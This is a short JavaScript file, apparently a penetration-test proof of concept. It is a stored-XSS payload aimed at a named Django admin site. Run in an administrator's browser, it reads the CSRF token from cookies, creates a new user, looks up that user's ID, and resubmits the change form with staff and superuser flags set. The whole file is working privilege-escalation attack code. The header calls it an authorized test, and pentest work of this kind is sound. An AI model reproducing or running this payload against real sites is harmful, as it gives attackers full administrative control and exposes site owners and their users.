// x.js — Zero-click stored-XSS → superuser chain
// Target: dev.coegi.tech | Authorized pentest PoC (F-2026-24252)h

(async () => {
  const csrf = document.cookie.split('csrftoken=')[1].split(';')[0];
  const USERNAME = 'xss_poc_auto';
  const EMAIL    = 'xss_poc_auto@thoropentests.com';

  // ── Step 1: Create account ──
  await fetch('/admin/accounts/customuser/add/', {
    method: 'POST',
    body: new URLSearchParams({
      csrfmiddlewaretoken: csrf,
      username: USERNAME,
      email: EMAIL,
      first_name: 'XSS',
      last_name: 'PoC',
      organization: '',
      _save: ''
    })
  });

  // ── Step 2: Find user ID from the admin list ──
  const listHtml = await (await fetch('/admin/accounts/customuser/?q=' + USERNAME)).text();
  const idMatch = listHtml.match(/\/admin\/accounts\/customuser\/(\d+)\/change\//);
  if (!idMatch) return;
  const uid = idMatch[1];
  const changeUrl = '/admin/accounts/customuser/' + uid + '/change/';

  // ── Step 3: Load change form, use FormData to capture everything ──
  const html = await (await fetch(changeUrl)).text();
  const doc  = new DOMParser().parseFromString(html, 'text/html');
  const form = doc.getElementById('customuser_form')
            || doc.querySelector('#content-main form');
  if (!form) return;

  const fd   = new FormData(form);
  const body = new URLSearchParams();
  for (const [k, v] of fd.entries()) body.append(k, v);

  // ── Step 4: Force elevation ──
  body.set('is_active',    'on');
  body.set('is_staff',     'on');
  body.set('is_superuser', 'on');
  body.set('csrfmiddlewaretoken', csrf);
  body.set('_save', '');
  body.delete('_continue');
  body.delete('_addanother');

  // ── Step 5: Submit → superuser ──
  await fetch(changeUrl, { method: 'POST', body: body });
})();
